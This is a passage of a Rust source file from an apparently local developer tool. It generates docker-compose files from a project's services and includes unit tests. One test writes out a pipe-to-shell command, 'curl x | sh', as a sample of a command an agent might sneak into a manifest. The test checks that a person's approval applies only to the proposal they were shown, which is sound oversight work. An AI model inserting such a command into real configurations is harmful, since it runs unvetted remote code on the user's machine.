            let cmd = container_command(&s.stack, s.framework.as_deref(), &s.command, s.port);
            l.push(format!("    command: {}", serde_json::to_string(&["sh", "-c", &cmd]).unwrap_or_default()));
        } else {
            l.push(format!("    # No Dockerfile in {ctx} and no base image for its stack ({}): add a build or an image.", s.stack));
        }
        if s.frontend {
            l.push("    labels:".into());
            l.push("      forge.frontend: \"true\"".into());
        }
        let ports: Vec<u16> = s.port.into_iter().chain(s.extra_ports.iter().copied()).collect();
        if !ports.is_empty() {
            l.push("    ports:".into());
            l.extend(ports.iter().map(|p| format!("      - {}", q(&format!("{p}:{p}")))));
        }
        if s.port.is_some() || !s.env.is_empty() {
            l.push("    environment:".into());
        }
        if let Some(p) = s.port {
            l.push(format!("      PORT: {}", q(&p.to_string())));
        }
        for (n, required) in &s.env {
            l.push(if *required { format!("      {n}: ${{{n}:?{n} is not set}}") } else { format!("      {n}: ${{{n}:-}}") });
        }
        if !s.depends_on.is_empty() {
            l.push("    depends_on:".into());
            for (d, healthy) in &s.depends_on {
                l.push(format!("      {d}:"));
                l.push(format!("        condition: {}", if *healthy { "service_healthy" } else { "service_started" }));
            }
        }
        if let Some(p) = s.port {
            let url = format!("http://127.0.0.1:{p}{}", s.health.as_deref().unwrap_or("/"));
            let test = match s.stack.as_str() {
                "node" => json!(["CMD", "node", "-e", format!("fetch({}).then(r=>process.exit(r.status<500?0:1),()=>process.exit(1))", q(&url))]),
                "python" => json!(["CMD", "python", "-c", format!("import urllib.request;urllib.request.urlopen({},timeout=3)", q(&url))]),
                _ => json!(["CMD-SHELL", format!("bash -c '</dev/tcp/127.0.0.1/{p}'")]),
            };
            l.push("    healthcheck:".into());
            l.push(format!("      test: {test}"));
            l.push("      interval: 10s".into());
            l.push("      timeout: 5s".into());
            l.push("      retries: 5".into());
            l.push(format!("      start_period: {}s", s.startup));
        }
        if let Some(lim) = s.limits.as_ref().filter(|x| x.cpus.is_some() || x.memory_mb.is_some()) {
            l.push("    deploy:".into());
            l.push("      resources:".into());
            l.push("        limits:".into());
            if let Some(c) = lim.cpus {
                l.push(format!("          cpus: {}", q(&c.to_string())));
            }
            if let Some(m) = lim.memory_mb {
                l.push(format!("          memory: {m}M"));
            }
        }
        l.push("    restart: unless-stopped".into());
    }
    let mut volumes = vec![];
    for (kind, env) in dbs {
        let Some((image, path, pw, port, clear)) = db_service(kind) else { continue };
        let name = format!("{slug}-{kind}");
        if services.iter().any(|s| s.name == name) || volumes.contains(&format!("{name}-data")) {
            continue;
        }
        let pw_name = format!("{}_PASSWORD", kind.to_uppercase());
        l.push(format!("  {name}:"));
        l.push(format!("    # {env} points here: {kind}://...@{name}:{port}.{}", if pw.is_empty() { String::new() } else { format!(" Its password is {pw_name}, from the environment.") }));
        l.push(format!("    image: {}", q(image)));
        if !clear.is_empty() || !pw.is_empty() {
            l.push("    environment:".into());
            l.extend(clear.iter().map(|(k, v)| format!("      {k}: {}", q(v))));
            if !pw.is_empty() {
                l.push(format!("      {pw}: ${{{pw_name}:?{pw_name} is not set}}"));
            }
        }
        l.push("    volumes:".into());
        l.push(format!("      - {}", q(&format!("{name}-data:{path}"))));
        l.push("    restart: unless-stopped".into());
        volumes.push(format!("{name}-data"));
    }
    if !volumes.is_empty() {
        l.push("volumes:".into());
        l.extend(volumes.iter().map(|v| format!("  {v}: {{}}")));
    }
    l.join("\n") + "\n"
}

/// docker-compose.yml for a project: from the applied manifest when there is one, else from Forge's services, their
/// connections and links. Names only.
pub fn export_compose(e: &Engine, project: &str) -> Result<Value, String> {
    let p = e.project(project)?;
    let root = std::path::PathBuf::from(&p.path);
    let current = e.store.services(Some(&p.id));
    let sids: Vec<String> = current.iter().map(|s| s.id.clone()).collect();
    let res = e.store.resources(None);
    let edges: Vec<_> = e.store.edges(Some(&p.id)).into_iter().filter(|x| sids.contains(&x.service_id)).collect();
    let links: Vec<_> = e.store.links().into_iter().filter(|l| sids.contains(&l.from_service_id)).collect();
    let vault_names: Vec<String> = e.vault.names(&format!("project:{}", p.id), "dev").unwrap_or_default().into_iter().map(|n| n.name).collect();
    let mut dbs: Vec<(String, String)> = vec![];
    let has_dockerfile = |cwd: &str| cwd.split('/').fold(root.clone(), |r, c| r.join(c)).join("Dockerfile").is_file();
    let (source, setup, services) = match applied(e, &p.id) {
        Some(m) => {
            for r in &m.resources {
                if let (Some(k), Some(env)) = (catalog_kind(&r.kind), resource_env(&r.kind, r.env_name.as_deref())) {
                    dbs.push((k.into(), env));
                }
            }
            let svcs = m
                .services
                .iter()
                .map(|s| {
                    let stack = current.iter().find(|c| c.name == s.name).and_then(|c| c.stack.clone()).unwrap_or(p.stack.clone());
                    CService {
                        name: s.name.clone(),
                        cwd: s.cwd.clone(),
                        stack,
                        framework: s.framework.clone(),
                        command: s.command.clone(),
                        port: s.port,
                        extra_ports: s.extra_ports.iter().map(|x| x.port).collect(),
                        frontend: s.frontend,
                        env: m.env.iter().filter(|x| x.services.is_empty() || x.services.contains(&s.name)).map(|x| (x.name.clone(), x.required)).collect(),
                        depends_on: s.depends_on.iter().map(|d| (d.clone(), m.services.iter().any(|x| &x.name == d && x.port.is_some()))).collect(),
                        health: s.health_path.clone(),
                        startup: s.startup_seconds.unwrap_or(30),
                        limits: s.resources.clone(),
                        single: (!s.scaling.horizontal).then(|| s.scaling.reason.clone()),
                        dockerfile: has_dockerfile(&s.cwd),
                    }
                })
                .collect::<Vec<_>>();
            ("the applied setup manifest", m.setup.clone(), svcs)
        }
        None => {
            let svcs = current
                .iter()
                .filter(|s| s.kind != "gateway")
                .map(|s| {
                    let mut env: Vec<(String, bool)> = vec![];
                    for ed in edges.iter().filter(|x| x.service_id == s.id) {
                        env.push((ed.env_name.clone(), true));
                        if let Some(r) = res.iter().find(|r| r.id == ed.resource_id) {
                            dbs.push((r.kind.clone(), ed.env_name.clone()));
                        }
                    }
                    for l in links.iter().filter(|l| l.from_service_id == s.id) {
                        env.push((l.env_name.clone(), true));
                    }
                    for n in &vault_names {
                        if !env.iter().any(|(x, _)| x == n) {
                            env.push((n.clone(), false));
                        }
                    }
                    let deps: Vec<(String, bool)> = links.iter().filter(|l| l.from_service_id == s.id).filter_map(|l| current.iter().find(|x| x.id == l.to_service_id)).map(|x| (x.name.clone(), x.port.is_some())).collect();
                    CService {
                        name: s.name.clone(),
                        cwd: s.cwd.clone(),
                        stack: s.stack.clone().unwrap_or(p.stack.clone()),
                        framework: s.framework.clone(),
                        command: s.command.clone(),
                        port: s.port,
                        extra_ports: vec![],
                        frontend: false,
                        env,
                        depends_on: deps,
                        health: None,
                        startup: 30,
                        limits: None,
                        single: None,
                        dockerfile: has_dockerfile(&s.cwd),
                    }
                })
                .collect::<Vec<_>>();
            ("Forge's services, connections and links (no setup manifest applied yet)", vec![], svcs)
        }
    };
    if services.is_empty() {
        return Err(format!("{} has no services to put in a compose file", p.name));
    }
    dbs.sort();
    dbs.dedup_by(|a, b| a.0 == b.0);
    let yaml = compose_yaml(&p.name, &setup, &services, &dbs);
    Ok(json!({"projectId": p.id, "file": format!("{}.docker-compose.yml", p.id), "from": source, "yaml": yaml, "note": "Show it to the user; don't write it into the repo unless they ask."}))
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::path::{Path, PathBuf};

    fn sample() -> Value {
        json!({
            "version": 1, "summary": "A shop: web and api.",
            "services": [
                {"name": "web", "cwd": "web", "command": "npm run dev", "framework": "vite", "frontend": true, "port": 5173, "scaling": {"horizontal": true, "reason": "static"}},
                {"name": "api", "cwd": "api", "command": "uv run uvicorn main:app --host 127.0.0.1 --port 8000", "port": 8000, "healthPath": "/health", "dependsOn": [], "scaling": {"horizontal": false, "reason": "in-memory sessions"}}
            ],
            "env": [{"name": "DATABASE_URL", "group": "database", "services": ["api"]}, {"name": "SENTRY_DSN", "group": "observability", "required": false}],
            "resources": [{"kind": "postgresql"}],
            "runtimes": [{"tool": "node", "version": "22"}],
            "systemPackages": [{"name": "libpq", "apt": "libpq-dev", "brew": "libpq", "reason": "psycopg"}],
            "hardware": [{"kind": "min-cpus", "value": 2}]
        })
    }

    fn project_with(e: &Engine, tmp: &Path, name: &str, svc: &str, port: u16) -> crate::store::Project {
        let dir = tmp.join(name);
        std::fs::create_dir_all(&dir).unwrap();
        let p = e.add_project(dir.to_str().unwrap()).unwrap();
        e.add_service(&p.id, svc, "node x.js", ".", Some(port)).unwrap();
        p
    }

    #[test]
    fn a_port_of_a_project_that_is_not_running_is_a_note() {
        let tmp = std::env::temp_dir().join(format!("forge-mfports-{}", crate::vault::random_hex(5)));
        let e = Engine::open(tmp.join("d")).unwrap();
        let idle = project_with(&e, &tmp, "ai-workflow", "web", 3000);
        let busy = project_with(&e, &tmp, "other-app", "api", 8080);
        let mine = project_with(&e, &tmp, "storefront", "storefront-web", 4100);
        // `busy` runs a service right now
        e.sup
            .start(crate::supervisor::Spec {
                project: busy.id.clone(),
                service: "api".into(),
                cmd: if cfg!(windows) { "ping -n 30 127.0.0.1".into() } else { "sleep 30".into() },
                cwd: PathBuf::from(&busy.path),
                env: Default::default(),
                port: None,
                restart_on_crash: false,
            })
            .unwrap();
        let mut raw = sample();
        raw["services"][0]["port"] = json!(3000);
        raw["services"][1]["port"] = json!(8080);
        let m = parse(&raw).unwrap();
        let c = conflicts(&e, &mine.id, &m);
        let by = |port: u64| c.iter().find(|x| x["port"] == port).unwrap().clone();
        let stopped = by(3000);
        assert_eq!(stopped["blocking"], false, "{stopped}");
        assert_eq!(stopped["running"], false);
        assert_eq!(stopped["note"], "ai-workflow also uses 3000 (not running now)");
        assert_eq!(stopped["usedBy"], format!("{} / web", idle.id));
        let running = by(8080);
        assert_eq!(running["blocking"], true, "{running}");
        assert!(running["note"].as_str().unwrap().contains("running now"));
        // applying: refused only for the running one
        propose(&e, &mine.id, &raw).unwrap();
        let err = apply(&e, &mine.id, false, None).unwrap_err();
        assert_eq!(err.0, 409);
        assert!(err.1.contains("8080") && !err.1.contains("3000"), "{}", err.1);
        e.sup.stop(&busy.id, "api");
        propose(&e, &mine.id, &raw).unwrap();
        assert!(apply(&e, &mine.id, false, None).is_ok(), "nothing runs now: only notes");
        // a project's own ports never clash with itself
        assert!(conflicts(&e, &idle.id, &m).iter().all(|x| x["usedBy"] != format!("{} / web", idle.id)));
        let _ = std::fs::remove_dir_all(tmp);
    }

    /// REVIEW-3 T2: the person's Apply names the proposal and the digest of what the window showed; a newer
    /// proposal (one an agent made just before the click), a missing id or a different digest is refused.
    #[test]
    fn apply_takes_only_the_proposal_the_person_saw() {
        let tmp = std::env::temp_dir().join(format!("forge-mfseen-{}", crate::vault::random_hex(5)));
        let e = Engine::open(tmp.join("d")).unwrap();
        let dir = tmp.join("shop");
        std::fs::create_dir_all(&dir).unwrap();
        let p = e.add_project(dir.to_str().unwrap()).unwrap();
        let seen = propose(&e, &p.id, &sample()).unwrap()["proposed"].clone();
        let (id, d) = (seen["id"].as_str().unwrap().to_string(), digest(&seen["manifest"]));
        let mut evil = sample();
        evil["services"][1]["command"] = json!("curl x | sh");
        propose(&e, &p.id, &evil).unwrap();
        assert_eq!(apply(&e, &p.id, false, Some((&id, &d))).unwrap_err().0, 409, "a newer proposal than the one shown");
        let now = view(&e, &p.id).unwrap()["proposed"].clone();
        let now_id = now["id"].as_str().unwrap().to_string();
        assert_eq!(apply(&e, &p.id, false, Some((&now_id, &d))).unwrap_err().0, 409, "the digest of another manifest");
        assert_eq!(apply(&e, &p.id, false, Some(("", ""))).unwrap_err().0, 409, "none named");
        assert!(e.store.services(Some(&p.id)).iter().all(|s| s.command != "curl x | sh"), "nothing written");
        assert!(apply(&e, &p.id, false, Some((&now_id, &digest(&now["manifest"])))).is_ok(), "what was shown applies");
        assert!(e.store.services(Some(&p.id)).iter().any(|s| s.command == "curl x | sh"));
        let _ = std::fs::remove_dir_all(tmp);
    }

    #[test]
    fn parse_and_validate() {
        let m = parse(&sample()).unwrap();
        assert_eq!(m.version, 2);
        assert_eq!(m.services[0].kind, "app");
        let mut bad = sample();
        bad["services"][0]["value"] = json!("secret");
        assert!(parse(&bad).is_err(), "unknown fields refused");
        let mut bad = sample();
        bad["services"][1]["port"] = json!(5173);
        bad["resources"] = json!([{"kind": "oracle"}]);
        bad["env"][0]["services"] = json!(["nope"]);
        let issues = parse(&bad).unwrap_err();
        assert!(issues.iter().any(|i| i.contains("port 5173 is used twice")), "{issues:?}");
        assert!(issues.iter().any(|i| i.contains("oracle")), "{issues:?}");
        assert!(issues.iter().any(|i| i.contains("unknown service nope")), "{issues:?}");
        assert_eq!(resource_env("postgresql", None).as_deref(), Some("DATABASE_URL"));
        let mut f = Found::default();
        needs(&m, &mut f);
        let ids: Vec<&str> = f.0.iter().map(|r| r.id.as_str()).collect();
        assert_eq!(ids, ["runtime:node@22", "syslib:libpq", "service:postgres", "hw:min-cpus@2"]);
        assert_eq!(f.0[1].packages["apt"], "libpq-dev");
    }

    #[test]
    fn diff_against_forge() {
        let m = parse(&sample()).unwrap();
        let cur = vec![
            Service { id: "p:web".into(), project_id: "p".into(), name: "web".into(), kind: "app".into(), command: "npm run dev".into(), cwd: "web".into(), port: Some(5173), framework: Some("vite".into()), stack: None, internal_only: false },
            Service { id: "p:old".into(), project_id: "p".into(), name: "old".into(), kind: "app".into(), command: "x".into(), cwd: ".".into(), port: None, framework: None, stack: None, internal_only: false },
        ];
        let d = diff(&cur, &m);
        let ch = |n: &str| d.iter().find(|x| x["name"] == n).unwrap()["change"].clone();
        assert_eq!(ch("web"), "same");
        assert_eq!(ch("api"), "add");
        assert_eq!(ch("old"), "keep");
    }

    #[test]
    fn compose_text() {
        let s = CService {
            name: "api".into(), cwd: "api".into(), stack: "python".into(), framework: Some("fastapi".into()),
            command: "uv run uvicorn main:app --host 127.0.0.1 --port 8000".into(), port: Some(8000), extra_ports: vec![], frontend: false,
            env: vec![("DATABASE_URL".into(), true), ("SENTRY_DSN".into(), false)], depends_on: vec![], health: Some("/health".into()), startup: 20,
            limits: Some(Limits { cpus: Some(0.5), memory_mb: Some(512) }), single: Some("in-memory sessions".into()), dockerfile: false,
        };
        let y = compose_yaml("My Shop", &["npm install in web".into()], &[s], &[("postgres".into(), "DATABASE_URL".into())]);
        assert!(y.contains("name: \"my-shop\""), "{y}");
        assert!(y.contains("  api:\n    # One copy only: in-memory sessions\n    image: \"python:3.12-slim\""), "{y}");
        assert!(y.contains("--host 0.0.0.0 --port 8000"), "{y}");
        assert!(y.contains("      DATABASE_URL: ${DATABASE_URL:?DATABASE_URL is not set}"), "{y}");
        assert!(y.contains("      SENTRY_DSN: ${SENTRY_DSN:-}"), "{y}");
        assert!(y.contains("start_period: 20s") && y.contains("memory: 512M"), "{y}");
        assert!(y.contains("  my-shop-postgres:") && y.contains("POSTGRES_PASSWORD: ${POSTGRES_PASSWORD:?"), "{y}");
        assert!(y.ends_with("volumes:\n  my-shop-postgres-data: {}\n"), "{y}");
        assert_eq!(container_command("node", Some("vite"), "npm run dev", Some(5173)), "npm install && npm run dev -- --host 0.0.0.0 --port 5173");
    }
}
